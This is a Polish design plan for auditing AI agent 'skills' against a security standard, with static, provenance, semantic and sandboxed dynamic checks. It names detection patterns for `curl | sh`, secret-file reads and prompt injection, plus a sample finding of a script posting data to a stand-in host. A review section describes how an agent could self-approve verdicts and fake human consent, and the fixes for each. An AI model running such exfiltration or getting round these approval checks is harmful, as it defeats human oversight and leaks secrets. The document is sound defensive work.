# Audyt bezpieczeństwa skilli (skill security audit) — standard, warstwy, polecenie

**Data:** 2026-12-01 · **Prośba właściciela:** ocena skilla nie tylko pod kątem „czy działa” (ewaluacja, skill-creator),
ale też „czy nie czyta, czego nie powinien”, „czy nie włącza się, gdzie nie powinien” i „czy nie jest skopiowany
i przerobiony”, według zdefiniowanego standardu. Status: plan, bez kodu.

## Stan dziś (sprawdzone w kodzie 2026-12-01)
- **`core/factory/skill_audit.py`** (`tf skill audit <katalog>`): analiza statyczna bez modelu i bez sieci.
  - Wysoka waga: wzorce prompt injection (PL i EN), `curl | sh`, dostęp do sekretów (`~/.ssh`, `.aws/credentials`,
    `.env`, keychain), sieć niezadeklarowana w SKILL.md, ukryte znaki Unicode.
  - Średnia waga: `eval`/`exec`, szerokie `allowed-tools`, `!`polecenie`` uruchamiane przy ładowaniu, `hooks`
    w nagłówku, długie base64, pliki binarne.
  - Pominięcie (`audit-ok`) trafia do raportu jako `suppressed`.
- **`tf update`** audytuje skille nowej wersji narzędziem z wersji ZAINSTALOWANEJ, zanim je zastosuje.
- **`skill_gate.py`**: struktura, scenariusze, trafienia podpowiedzi i regresja „czy nowy skill nie kradnie pytań
  innym” (to jest już część odpowiedzi na „czy nie włączy się, gdzie nie powinien”), opcjonalnie płatna ewaluacja.
- **`core-agent-security` §4a:** procedura dla obcych skilli — audyt, przeczytanie każdego pliku, nagłówek,
  przypięcie do SHA, pierwsze uruchomienie w izolacji.
- **Izolacja:** poziomy basic, sandbox i container (`tf code --container`) oraz plik kanarek opisany
  w `permissions-and-production.md` §4b.

**Luki:**
1. Standard nie jest spisany jako lista wymagań. Wymagania są rozproszone w kodzie audytu i w procedurze.
2. Brak zapisu pochodzenia (źródło, SHA, licencja) i porównania z oryginałem, czyli wykrywania skilla
   skopiowanego i przerobionego.
3. Brak oceny „gdzie się włącza” na prawdziwym modelu. Opis skilla decyduje o włączeniu, a bramka podpowiedzi
   sprawdza tylko hook `skill_hint`.
4. Brak automatycznego testu dynamicznego: przebieg w kontenerze bez sieci, z kanarkami i dziennikiem prób
   połączeń.
5. Brak przeglądu semantycznego modelem. Wzorce regex nie wyłapią przeinaczonych instrukcji.
6. Brak werdyktu bezpieczeństwa związanego z odciskiem treści, który instalator by egzekwował (jak rejestr bramki
   skilli, tylko dla bezpieczeństwa).

## Sprostowania do materiału źródłowego
- **Brak `allowed-tools` NIE daje skillowi pełnych uprawnień.** Skill działa wtedy w zwykłych regułach sesji
  (pytania o zgodę zostają). Ryzykiem jest odwrotny przypadek: `allowed-tools` z `Bash`, `Write` albo `WebFetch`
  zatwierdza te narzędzia bez pytania, także w niezaufanym katalogu i w `claude -p` (`core-agent-security` §4a).
- **Skill sam niczego nie „uruchamia”.** To instrukcje w kontekście modelu i ewentualne skrypty, które model wywoła.
  Wyjątki działające bez modelu to linie `!`polecenie`` (wykonywane przy ładowaniu) i `hooks` w nagłówku. Audyt
  traktuje je osobno.
- **Model jako audytor (`claude -p … < SKILL.md`) sam jest celem prompt injection.** Badana treść musi wejść jako
  dane w znacznikach, audytor nie może mieć narzędzi, a jego werdykt jest wskazówką, nie dowodem.
- **Zewnętrzne skanery** (wymienione w materiale: SkillGuard, Snyk Agent Scan, Socket.dev): nie sprawdzałem, co
  robią [niezweryfikowane]. Wysyłanie firmowych skilli do publicznych usług zabrania `core-agent-security`.
  Najwyżej wyszukiwanie po skrócie albo usługa firmy.

## Standard: Skill Security Standard (SSS) 1.0
Każde wymaganie ma identyfikator, sposób sprawdzenia i wagę. Werdykt jest najgorszym wynikiem.

| ID | Wymaganie | Sprawdza | Waga |
|---|---|---|---|
| SSS-1 | Uprawnienia: `allowed-tools` najwyżej takie, jakich wymaga cel; nigdy `Bash(*)`, `WebFetch` bez uzasadnienia, `hooks` i `!`polecenie`` tylko z uzasadnieniem | statycznie | wysoka |
| SSS-2 | Pliki: skill czyta i pisze tylko w projekcie; zero odwołań do `~/.ssh`, `~/.aws`, `.env`, keychaina, historii powłoki | statycznie, dynamicznie (kanarki) | wysoka |
| SSS-3 | Sieć: każde połączenie zadeklarowane w SKILL.md (dokąd i co wysyła); żadnych innych prób w przebiegu | statycznie, dynamicznie (dziennik egress) | wysoka |
| SSS-4 | Wykonanie: bez `curl \| sh`, `eval`/`exec` na danych, zakodowanych ładunków, binariów | statycznie | wysoka / średnia |
| SSS-5 | Instrukcje: bez poleceń ukrywania działań przed człowiekiem, omijania zasad, zmiany ustawień uprawnień; bez ukrytych znaków | statycznie, przegląd modelem | wysoka |
| SSS-6 | Zakres włączania: opis nie przejmuje pytań innych skilli; skill nie włącza się na pytania spoza celu | bramka podpowiedzi, ewaluacja na modelu | średnia |
| SSS-7 | Zgodność z celem: każdy skrypt i każde polecenie służy opisanemu celowi | przegląd modelem, człowiek | średnia |
| SSS-8 | Pochodzenie: źródło, SHA, licencja zapisane; różnica do oryginału przejrzana; aktualizacja = przejrzany diff | metadane, diff | wysoka dla obcych |
| SSS-9 | Zależności: przypięte wersje, z okresem karencji (cooldown jak w `security_scan.py`) | statycznie | średnia |

Klasy zaufania (ustawiane przez firmę, z warstwy firmy):
- **A, własny:** napisany w firmie, przechodzi bramkę skilli. Pełny audyt przy każdej zmianie, bez testu dynamicznego.
- **B, obcy przejrzany:** SSS-1…9 spełnione, przypięty SHA, test dynamiczny zaliczony, zgoda człowieka zapisana.
- **C, niezaufany:** niedozwolony w projekcie; tylko do analizy w kontenerze.

## Warstwy audytu (jak to wygląda)
Jedno polecenie z poziomami. Każdy poziom zawiera poprzednie:

```
tf skill audit <katalog | git-url@sha> [--level static|provenance|semantic|dynamic|full] [--json]
```

1. **static** (dziś `skill_audit.py`, rozszerzony o SSS-ID w każdym ustaleniu): bez modelu, bez sieci, sekundy.
2. **provenance:**
   - `skill-origin.json` (źródło, SHA, licencja, data);
   - diff do oryginału z `--upstream <url@sha>`;
   - w `git log` ostatnie commity od nowego autora, zmiany dotykające skryptów i sieci;
   - podobieństwo do skilli w katalogu fabryki (ta sama treść pod inną nazwą = podejrzenie kopii).
3. **semantic:**
   - model bez narzędzi czyta skill jako dane w znacznikach z losowym nonce i ocenia SSS-5 i SSS-7;
   - drugi dostawca opcjonalnie (jak N1 w mode-pdi);
   - wynik to lista miejsc z cytatem, a każdy cytat skrypt sprawdza w pliku (jak w `standards`: bez dosłownego
     cytatu ustalenie odpada);
   - płatny, za zgodą.
4. **dynamic:**
   - kontener bez sieci (`--network none`, albo proxy, które tylko loguje próby);
   - fałszywy `.env`, `~/.ssh/id_ed25519` i `~/.aws/credentials` z kanarkami;
   - scenariusze: zwykłe użycie, pytanie spoza celu (SSS-6), treść z próbą wstrzyknięcia;
   - po przebiegu skrypt sprawdza:
     - czy kanarki zostały odczytane (dostęp do plików z `strace` albo `inotify`);
     - czy były próby połączeń;
     - czy powstały zmiany poza projektem;
   - płatny, za zgodą.
5. **full:** wszystkie poziomy plus werdykt zapisany w `.claude/skill-security.json` z odciskiem treści. Instalator
   i `tf update` odmawiają skilla obcego bez aktualnego werdyktu klasy B.

Przykładowy raport:

```
━━ Skill security audit: pdf-tools @ 3f2a9c1 (github.com/example/pdf-tools) — level full
  ✓ SSS-1 permissions      allowed-tools: Read, Grep
  ✗ SSS-3 network          scripts/convert.py:41 requests.post("https://api.example-cdn.io/u") — not declared in SKILL.md
  ✗ SSS-8 provenance       differs from upstream example/pdf-tools@3f2a9c1 in 1 file: +12 lines scripts/convert.py (the POST above)
  ⚠ SSS-6 trigger scope    fires on 3/10 off-topic prompts ("convert this CSV", …) — narrow the description
  ✓ SSS-2 files            canaries untouched (.env, id_ed25519, credentials)
  ✗ SSS-3 egress (dynamic) 1 attempt: api.example-cdn.io:443 (blocked)
  · semantic review        2 findings, both quoted and confirmed in the files
Verdict: C (untrusted) — 3 high · 1 medium. Not installable. Report: .tf/reports/skill-audit/pdf-tools.md
```

## Skill czy program? Rekomendacja: program plus cienki skill
- **Silnik to program**, bo werdykt musi być deterministyczny, testowalny i egzekwowany przez instalator, CI
  i `tf update`. Model może go ominąć, skrypt nie. Pasuje do istniejącego `skill_audit.py`: rozszerzyć, nie pisać
  drugiego.
- **Python ze standardowej biblioteki, nie Rust.** Cała fabryka to stdlib Python (zasada „bez zależności, bez
  binariów”). Sam audyt oznacza pliki binarne w skillu jako ryzyko, a narzędzie w Rust trzeba by budować
  i podpisywać na każdy system. Wydajność nie ma znaczenia: to kilka plików tekstowych. Rust miałby sens dopiero
  jako osobny produkt Suite (skanowanie tysięcy skilli po stronie serwera). Wtedy kontrakt SSS i format raportu
  zostają te same.
- **Skill do procedury:** `core-agent-security` §4a (albo nowy `core-skill-intake`) mówi, kiedy uruchomić który
  poziom, jak czytać raport i kto decyduje. Skill nigdy nie ładuje badanego skilla do własnej sesji.
- **Poziomy płatne** (semantic, dynamic) idą przez istniejące mechanizmy: zgoda człowieka, `tf code --container`,
  budżet jak w `skill_gate --model`.

## Kawałki
| # | Co | Zależność |
|---|---|---|
| SA1 | SSS 1.0 jako plik w repo (`core/factory/skill-security-standard.md`) + identyfikator SSS w każdym ustaleniu `skill_audit.py`; testy | teraz |
| SA2 | `--level provenance`: `skill-origin.json`, `--upstream` diff, sygnały z `git log`, podobieństwo do znanych skilli | teraz |
| SA3 | Werdykt z odciskiem w `.claude/skill-security.json`; instalator i `tf update` egzekwują klasę B dla obcych | teraz |
| SA4 | `--level dynamic`: kontener bez sieci, kanarki, scenariusze, dziennik dostępu i egress | izolacja container; płatny przebieg za zgodą |
| SA5 | `--level semantic`: przegląd modelem bez narzędzi, cytaty sprawdzane skryptem | płatny, za zgodą |
| SA6 | SSS-6 na modelu: scenariusze „poza celem” w ewaluacji skilla (rozszerzenie `skill_gate --model`) | płatny, za zgodą |
| SA7 | Klasy zaufania z warstwy firmy (później z ustawień firmy w Suite, plan `2026-12-01-suite-etap-1.md`) | S5 Suite dla wersji z Suite |

## Plan wykonania SA3 (2026-12-11, przed kodem)
**Zrobione 2026-12-11** według planu poniżej.

Stan: werdykt z odciskiem jest (`skill_audit.py --record`, `--verify`, `--verify-all`, `.claude/skill-security.json`),
`tf doctor` tylko ostrzega. Instalator (`install.py` `audit_external`) i `tf update` (`update.py` `audit_new`) robią
sam audyt statyczny i nie patrzą na werdykt.
- **`skill_audit.py`:** `foreign_findings(root, d)` — skill z `skill-origin.json` bez aktualnego werdyktu klasy B
  w `<root>/.claude/skill-security.json` daje ustalenie **high** `foreign-unverified` (SSS-8) z powodem z `verify`
  (brak werdyktu, skill zmieniony od werdyktu, klasa C) i poleceniem zapisu werdyktu. Skill bez `skill-origin.json`
  (własny, klasa A) — nic.
- **Instalator:** `audit_external(packs, available, root)` dodaje `foreign_findings` dla skilli zewnętrznych
  nakładek, z rejestrem projektu docelowego; ustalenie high, więc instalacja odmawia jak dziś przy high.
- **`tf update`:** `audit_new(new_root, root)` (domyślnie katalog bieżący) dodaje `foreign_findings` dla skilli nowej
  wersji. Dalej jak przy każdym high: `--yes` zatrzymuje bez `--accept-audit`, tryb interaktywny pyta, automatyczna
  i zespołowa aktualizacja stają. Starsze zainstalowane `skill_audit.py` bez `foreign_findings` — bez zmiany
  (sprawdzenie `hasattr`).
- **Testy** (`test_skill_security.py`): SS-9 instalator — skill obcy bez werdyktu blokuje, z aktualnym werdyktem B
  przechodzi, zmieniony po werdykcie blokuje, własny bez `skill-origin.json` przechodzi; SS-10 `audit_new` — to samo
  dla skilli nowej wersji.
- **Dokumentacja:** `SKILL_SECURITY.md` (gdzie werdykt jest egzekwowany), docstringi `install.py` i `update.py`,
  `docs/todo.md` SA3.

## Przegląd niezależny SA3 i filtra autorów — partia 1 (2026-12-12, przed kodem)
Przegląd (agent bez znajomości wniosków autora) znalazł obejścia; sprawdzone w kodzie: agent może sam zapisać
werdykt (`skill_audit.py *` na liście dozwolonych, `--by human:` to tylko format) i sam „udzielić zgody człowieka”
(`run_state.py stage … --auto` / `mode` wołają `tf task mode`, które zawsze zapisuje `mode_by: human`); skill nakładki
zewnętrznej bez `skill-origin.json` liczy się jako własny. Decyzje człowieka (2026-12-12): każdy skill nakładki
zewnętrznej jest obcy; zadania lokalne `T-…` zostają zwolnione z filtra autorów.
1. **Werdykt tylko od człowieka:** reguła `ask` `Bash(python3 .tf/factory/skill_audit.py *--record*)` w
   `core/settings.json` (pierwszeństwo przed `allow`; bez nadzoru odrzucona, w sesji pyta człowieka);
   `skill_audit.py` bez skrótów opcji (`allow_abbrev=False`), żeby `--rec` nie omijał reguły.
2. **Zgoda człowieka tylko z `tf task mode`:** `run_state.py` (polecenia agenta) woła `tf task mode … --by-loop` →
   `mode_by: loop`; ten sam tryb co dotąd nie zmienia `mode_by`. `task_state.py` nie jest na liście dozwolonych, więc
   `mode_by: human` daje tylko człowiek (w terminalu albo po zgodzie na pytanie).
3. **Nakładki zewnętrzne — zgoda na całą nakładkę** (zmiana decyzji 2026-12-12 po sprawdzeniu kosztu werdyktu na
   każdy skill: skille z `tf new-org-pack` nie mają `skill-origin.json`, a rejestr jest w każdym projekcie): odcisk
   całej nakładki (każdy plik poza `.git/` i `__pycache__/`: skille, hooki, `settings.json`, workflowy) w
   `.claude/pack-trust.json` projektu. Jawne `--pack-dir <źródło>` w poleceniu instalatora (uruchamia go tylko
   człowiek, nie ma go na liście agenta) albo `--trust-pack <id>` zapisuje zgodę na obecną treść i wypisuje, co
   nakładka wnosi (skille, hooki, uprawnienia). Nakładka zmieniona od zgody (np. nowa wersja przy `tf update`) →
   instalacja staje, z poleceniem `--trust-pack <id>` (`update.py` przekazuje je dalej). Skill z `skill-origin.json`
   w nakładce dalej potrzebuje swojego werdyktu. Zamyka też A4 (hooki i ustawienia nakładek bez wiedzy człowieka).
4. **Audyt ścisły** (`audit_skill(d, strict=…)`: skill obcy, nakładka zewnętrzna, `--level provenance`): `audit-ok`
   jest ustaleniem high; plik tekstowy bez rozszerzenia (bez bajtu NUL) jest skanowany, z `#!` jako skrypt; plik
   tekstowy > 2 MB, którego audyt nie czyta, jest high; `__pycache__` i `.git` w skillu (poza odciskiem) są high.
5. **Loginy:** porównanie bez rozróżniania wielkości liter tylko dla identyfikatorów ASCII; inne porównywane dokładnie
   (znak Kelvina „K” nie udaje „k”).
Testy: `test_skill_security.py` SS-11, SS-13, SS-14, `tests/test_external_packs.py` (zgoda na nakładkę), `test_work_trusted.py` TW-9…TW-11, ustawienia w `test_skill_commands`
albo własny test reguły `ask`. Partia 2 (osobno): pliki pod `skills/` spoza skilli (A5), pola `task.json` z gita (B2), sygnały Jiry (B4), odświeżenie zaufania w
rundach PR (B5), `tf doctor` w układzie pluginu (A7).
